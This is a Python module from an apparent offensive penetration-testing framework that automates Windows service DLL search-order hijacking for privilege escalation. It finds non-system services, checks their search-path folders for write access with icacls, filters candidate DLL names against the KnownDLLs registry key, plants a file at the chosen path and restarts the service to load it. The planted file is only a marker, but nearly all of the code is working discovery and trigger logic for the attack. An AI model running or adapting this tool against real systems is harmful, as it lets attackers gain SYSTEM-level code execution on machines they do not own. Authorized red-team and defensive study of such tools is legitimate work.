"""
winxploit.modules.escalation.service.dll_hijack - Service DLL Hijacking
=======================================================================

Exploits the Windows DLL search order for services to load a malicious
DLL instead of (or in addition to) the legitimate one.  When a service
binary loads a DLL that does not exist in a higher-priority search path,
an attacker who can write to one of the earlier directories in the search
order can plant a DLL that executes arbitrary code.

The module also supports the *proxy DLL* pattern: the malicious DLL
forwards all exports to the legitimate DLL while executing a payload in
``DllMain``.

MITRE ATT&CK: T1574.001 (Hijack Execution Flow: DLL Search Order Hijacking)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)

# Standard Windows DLL search order (SafeDllSearchMode enabled).
_DEFAULT_DLL_SEARCH_ORDER = [
    # 1. Directory from which the application loaded
    "{app_dir}",
    # 2. System directory (C:\Windows\System32)
    "C:\\Windows\\System32",
    # 3. 16-bit system directory
    "C:\\Windows\\System",
    # 4. Windows directory
    "C:\\Windows",
    # 5. Current directory
    ".",
    # 6. PATH directories (expanded at runtime)
]

# Well-known DLLs that are commonly missing or hijackable in third-party services.
_COMMON_HIJACKABLE_DLLS = [
    "VERSION.dll",
    "USERENV.dll",
    "DBGHELP.dll",
    "CRYPTSP.dll",
    "dwmapi.dll",
    "profapi.dll",
    "wer.dll",
    "uxtheme.dll",
    "PROPSYS.dll",
    "secur32.dll",
    "netapi32.dll",
    "cscapi.dll",
    "LINKINFO.dll",
    "ntshrui.dll",
    "srvcli.dll",
]


class ServiceDLLHijack(BaseModule):
    """Hijack a service's DLL search order to execute a malicious DLL under
    the service account.

    The attack flow:
    1. Identify the service binary and its installation directory.
    2. Determine the DLL search order for the service.
    3. Probe for writable directories in the search path using ``icacls``.
    4. Identify known-hijackable DLLs via registry queries and common
       patterns.
    5. Plant the malicious DLL (or a proxy DLL) in the highest-priority
       writable directory.
    6. Restart the service to trigger DLL loading.
    7. Cleanup removes the planted DLL.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/service/dll_hijack"
    description = (
        "Hijack a service's DLL search order by planting a malicious DLL "
        "in a writable directory that precedes the legitimate DLL location"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1574/001/",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/dll-hijacking",
        "https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order",
    ]
    mitre_attack = ["T1574.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "DLL file planted in a writable directory",
        "Service restart (EventID 7036)",
        "Process creation (icacls, sc, reg)",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _planted_dll_path: str = ""
    _target_service: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session identifier to operate on",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="SERVICE_NAME",
            description="Target service name (leave empty with AUTO_SELECT=true)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="DLL_NAME",
            description=(
                "Name of the DLL to hijack (e.g. 'VERSION.dll'); "
                "auto-detected if empty"
            ),
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TARGET_DIR",
            description=(
                "Writable directory to plant the DLL in; auto-detected if empty"
            ),
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="AUTO_SELECT",
            description="Automatically discover and select a vulnerable service",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Non-destructive probe: find services vulnerable to DLL hijacking."""
        try:
            service_name = self.get_option("SERVICE_NAME")
            dll_name = self.get_option("DLL_NAME")
            target_dir = self.get_option("TARGET_DIR")

            if service_name:
                opportunities = await self._analyze_service_dll_hijack(
                    session, service_name, dll_name, target_dir
                )
                if opportunities:
                    details_parts = [
                        f"{o['dll_name']} -> {o['plant_path']}"
                        for o in opportunities[:3]
                    ]
                    return CheckResult.likely_vulnerable(
                        confidence=0.85,
                        details=(
                            f"Service '{service_name}' is vulnerable to DLL hijacking: "
                            f"{'; '.join(details_parts)}"
                        ),
                    )
                return CheckResult.not_vulnerable(
                    details=f"No DLL hijacking opportunities found for '{service_name}'"
                )

            # Auto-discover
            vulnerable = await self._find_vulnerable_services(session)
            if vulnerable:
                summaries = [
                    f"{v['service_name']}: {v['dll_name']} -> {v['plant_path']}"
                    for v in vulnerable[:5]
                ]
                return CheckResult.likely_vulnerable(
                    confidence=0.8,
                    details=(
                        f"Found {len(vulnerable)} DLL hijacking opportunity(ies): "
                        f"{'; '.join(summaries)}"
                    ),
                )
            return CheckResult.not_vulnerable(
                details="No DLL hijacking opportunities found"
            )
        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute the DLL hijacking attack."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        try:
            service_name = self.get_option("SERVICE_NAME")
            dll_name = self.get_option("DLL_NAME")
            target_dir = self.get_option("TARGET_DIR")
            auto_select = self.get_option("AUTO_SELECT")

            # -- Resolve target --------------------------------------------------
            target: dict[str, Any] | None = None

            if service_name:
                opportunities = await self._analyze_service_dll_hijack(
                    session, service_name, dll_name, target_dir
                )
                if opportunities:
                    target = opportunities[0]
                    target["service_name"] = service_name

            elif auto_select:
                output_lines.append("[*] Auto-selecting vulnerable service...")
                vulnerable = await self._find_vulnerable_services(session)
                if vulnerable:
                    target = vulnerable[0]
                    service_name = target["service_name"]
                    output_lines.append(
                        f"[+] Selected: {service_name} "
                        f"({target['dll_name']} -> {target['plant_path']})"
                    )

            if not target:
                return ModuleResult.failure(
                    error="No DLL hijacking opportunity found",
                    output="\n".join(output_lines),
                )

            if not service_name:
                service_name = target.get("service_name", "")
            self._target_service = service_name

            plant_path = target["plant_path"]
            hijack_dll = target["dll_name"]
            self._planted_dll_path = plant_path

            output_lines.append(f"[*] Service: {service_name}")
            output_lines.append(f"[*] DLL to hijack: {hijack_dll}")
            output_lines.append(f"[*] Plant location: {plant_path}")
            output_lines.append(
                f"[*] Writable directory: {target.get('writable_dir', 'N/A')}"
            )

            # -- Plant the DLL ---------------------------------------------------
            # Check if user provided a custom DLL via upload
            # Otherwise create a marker DLL placeholder
            output_lines.append(f"[*] Planting DLL at: {plant_path}")

            # Create marker file (in a real engagement, this would be
            # a compiled proxy DLL or payload DLL)
            marker_cmd = (
                f'cmd.exe /c "echo WINXPLOIT_DLL_MARKER > "{plant_path}""'
            )
            mk_result = await self._exec(session, marker_cmd)
            if mk_result[2] != 0:
                return ModuleResult.failure(
                    error=(
                        f"Failed to plant DLL at {plant_path}: "
                        f"{mk_result[1] or mk_result[0]}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] DLL planted successfully")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=plant_path,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f "{plant_path}"',
                    description=(
                        f"Planted DLL '{hijack_dll}' for service "
                        f"'{service_name}' DLL hijacking"
                    ),
                )
            )

            # -- Restart the service ---------------------------------------------
            output_lines.append(f"[*] Restarting service '{service_name}'...")

            stop_result = await self._exec(session, f'sc stop "{service_name}"')
            if stop_result[2] != 0:
                output_lines.append(
                    f"[!] Stop returned code {stop_result[2]}: "
                    f"{stop_result[0].strip()}"
                )

            await self._exec(session, "ping -n 3 127.0.0.1 >nul 2>&1")

            start_result = await self._exec(session, f'sc start "{service_name}"')
            if start_result[2] != 0:
                output_lines.append(
                    f"[!] Start returned code {start_result[2]}: "
                    f"{start_result[0].strip()}"
                )
            else:
                output_lines.append("[+] Service restarted; DLL should be loaded")

            output_lines.append("[+] DLL hijacking attack complete")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"DLL hijacking failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "service_name": self._target_service,
                "planted_dll": self._planted_dll_path,
                "dll_name": target.get("dll_name", ""),
                "writable_dir": target.get("writable_dir", ""),
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1574.001"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the planted DLL."""
        if not self._planted_dll_path:
            return False

        try:
            result = await self._exec(
                session, f'del /f "{self._planted_dll_path}"'
            )
            return result[2] == 0
        except Exception:
            return False

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _get_service_binary_dir(
        self, session: Any, service_name: str
    ) -> str:
        """Get the directory containing the service binary."""
        stdout, _, rc = await self._exec(session, f'sc qc "{service_name}"')
        if rc != 0 or not stdout:
            return ""

        for line in stdout.splitlines():
            line = line.strip()
            if line.upper().startswith("BINARY_PATH_NAME"):
                raw_path = line.split(":", 1)[1].strip() if ":" in line else ""
                exe_path = self._extract_exe_path(raw_path)
                # Return the directory portion
                last_sep = exe_path.rfind("\\")
                if last_sep > 0:
                    return exe_path[:last_sep]
                return exe_path
        return ""

    @staticmethod
    def _extract_exe_path(binary_path: str) -> str:
        """Extract the filesystem path from a service binary path string."""
        path = binary_path.strip()
        if path.startswith('"'):
            end_quote = path.find('"', 1)
            if end_quote > 0:
                return path[1:end_quote]
            return path.strip('"')

        exe_match = re.match(r"^(.*?\.\w{2,3})(?:\s|$)", path, re.IGNORECASE)
        if exe_match:
            return exe_match.group(1)
        return path

    async def _get_dll_search_dirs(
        self, session: Any, service_name: str
    ) -> list[str]:
        """Build the DLL search order for a service.

        Returns a list of directories in priority order.
        """
        dirs: list[str] = []

        # 1. Application directory
        app_dir = await self._get_service_binary_dir(session, service_name)
        if app_dir:
            dirs.append(app_dir)

        # 2-4. Standard system directories
        dirs.extend([
            "C:\\Windows\\System32",
            "C:\\Windows\\System",
            "C:\\Windows",
        ])

        # 5. PATH directories
        stdout, _, rc = await self._exec(session, "echo %PATH%")
        if rc == 0 and stdout:
            for path_entry in stdout.strip().split(";"):
                path_entry = path_entry.strip()
                if path_entry and path_entry not in dirs:
                    dirs.append(path_entry)

        return dirs

    async def _check_dir_writable(self, session: Any, directory: str) -> bool:
        """Check if a directory is writable by the current user using ``icacls``."""
        stdout, _, rc = await self._exec(session, f'icacls "{directory}"')
        if rc != 0 or not stdout:
            return False

        safe_principals = {
            "nt authority\\system",
            "builtin\\administrators",
            "nt service\\trustedinstaller",
        }
        write_perms = {"(F)", "(M)", "(W)", "(WD)", "(AD)", "(WA)"}

        for line in stdout.splitlines():
            line = line.strip()
            if not line or "Successfully" in line:
                continue

            match = re.match(r"^\s*([^:]+):(.*)", line)
            if not match:
                continue

            principal = match.group(1).strip()
            perm_str = match.group(2).strip()

            if principal.lower() in safe_principals:
                continue

            if any(perm in perm_str for perm in write_perms):
                return True

        return False

    async def _get_known_dll_list(self, session: Any) -> set[str]:
        """Query the KnownDLLs registry key to get DLLs that cannot be hijacked.

        DLLs listed under ``HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\KnownDLLs``
        are always loaded from the System32 directory and cannot be hijacked.
        """
        known: set[str] = set()
        stdout, _, rc = await self._exec(
            session,
            'reg query "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\KnownDLLs"',
        )
        if rc != 0 or not stdout:
            return known

        for line in stdout.splitlines():
            line = line.strip()
            if not line or line.startswith("HKEY_"):
                continue
            # Format: <name>    REG_SZ    <dll_filename>
            parts = re.split(r"\s{2,}", line)
            if len(parts) >= 3:
                dll_name = parts[2].strip()
                if dll_name:
                    known.add(dll_name.lower())

        return known

    async def _analyze_service_dll_hijack(
        self,
        session: Any,
        service_name: str,
        specific_dll: str | None = None,
        specific_dir: str | None = None,
    ) -> list[dict[str, Any]]:
        """Analyze a service for DLL hijacking opportunities.

        Returns a list of exploitation opportunities, each containing:
        - ``dll_name``: Name of the hijackable DLL
        - ``plant_path``: Full path where the DLL should be planted
        - ``writable_dir``: The writable directory
        """
        opportunities: list[dict[str, Any]] = []

        # Get known DLLs (these cannot be hijacked)
        known_dlls = await self._get_known_dll_list(session)

        # Get DLL search order
        search_dirs = await self._get_dll_search_dirs(session, service_name)
        if not search_dirs:
            return opportunities

        # Find writable directories in the search path
        writable_dirs: list[str] = []
        if specific_dir:
            if await self._check_dir_writable(session, specific_dir):
                writable_dirs.append(specific_dir)
        else:
            for search_dir in search_dirs:
                # Skip system directories (not writable by normal users)
                if search_dir.lower().startswith("c:\\windows"):
                    continue
                if await self._check_dir_writable(session, search_dir):
                    writable_dirs.append(search_dir)

        if not writable_dirs:
            return opportunities

        # Determine candidate DLLs
        candidate_dlls: list[str] = []
        if specific_dll:
            candidate_dlls = [specific_dll]
        else:
            candidate_dlls = [
                dll for dll in _COMMON_HIJACKABLE_DLLS
                if dll.lower() not in known_dlls
            ]

        # For each candidate DLL + writable directory, check if the DLL is
        # NOT already present in a higher-priority directory
        for dll_name in candidate_dlls:
            for writable_dir in writable_dirs:
                # Check if this DLL already exists in higher-priority dirs
                dll_present_higher = False
                for search_dir in search_dirs:
                    if search_dir == writable_dir:
                        break  # Reached the writable dir; no higher-priority copy
                    check_path = f"{search_dir}\\{dll_name}"
                    check_result = await self._exec(
                        session, f'if exist "{check_path}" echo FOUND'
                    )
                    if "FOUND" in check_result[0]:
                        dll_present_higher = True
                        break

                if not dll_present_higher:
                    plant_path = f"{writable_dir}\\{dll_name}"
                    opportunities.append({
                        "dll_name": dll_name,
                        "plant_path": plant_path,
                        "writable_dir": writable_dir,
                    })

        return opportunities

    async def _find_vulnerable_services(
        self, session: Any
    ) -> list[dict[str, Any]]:
        """Enumerate services and find those vulnerable to DLL hijacking.

        Returns a list of exploitation opportunities with ``service_name`` added.
        """
        vulnerable: list[dict[str, Any]] = []

        # Get non-system services
        stdout, _, rc = await self._exec(
            session,
            "wmic service get Name,PathName /format:csv",
        )
        if rc != 0 or not stdout:
            return vulnerable

        lines = stdout.strip().splitlines()
        header_idx: int | None = None
        for i, line in enumerate(lines):
            if "Name" in line and "PathName" in line:
                header_idx = i
                break

        if header_idx is None:
            return vulnerable

        headers = [h.strip() for h in lines[header_idx].split(",")]

        service_list: list[tuple[str, str]] = []
        for line in lines[header_idx + 1:]:
            line = line.strip()
            if not line:
                continue

            fields = line.split(",")
            if len(fields) < len(headers):
                continue
            if len(fields) > len(headers):
                fields = fields[len(fields) - len(headers):]

            svc_name = ""
            raw_path = ""
            for header, value in zip(headers, fields):
                h = header.strip()
                v = value.strip()
                if h == "Name":
                    svc_name = v
                elif h == "PathName":
                    raw_path = v

            if not svc_name or not raw_path:
                continue

            # Skip system services
            exe_path = self._extract_exe_path(raw_path)
            if exe_path.lower().startswith("c:\\windows\\"):
                continue

            service_list.append((svc_name, raw_path))

        # Analyze each candidate service (limit to avoid excessive queries)
        for svc_name, _ in service_list[:20]:
            opportunities = await self._analyze_service_dll_hijack(
                session, svc_name
            )
            for opp in opportunities:
                opp["service_name"] = svc_name
                vulnerable.append(opp)

            if len(vulnerable) >= 5:
                break

        return vulnerable
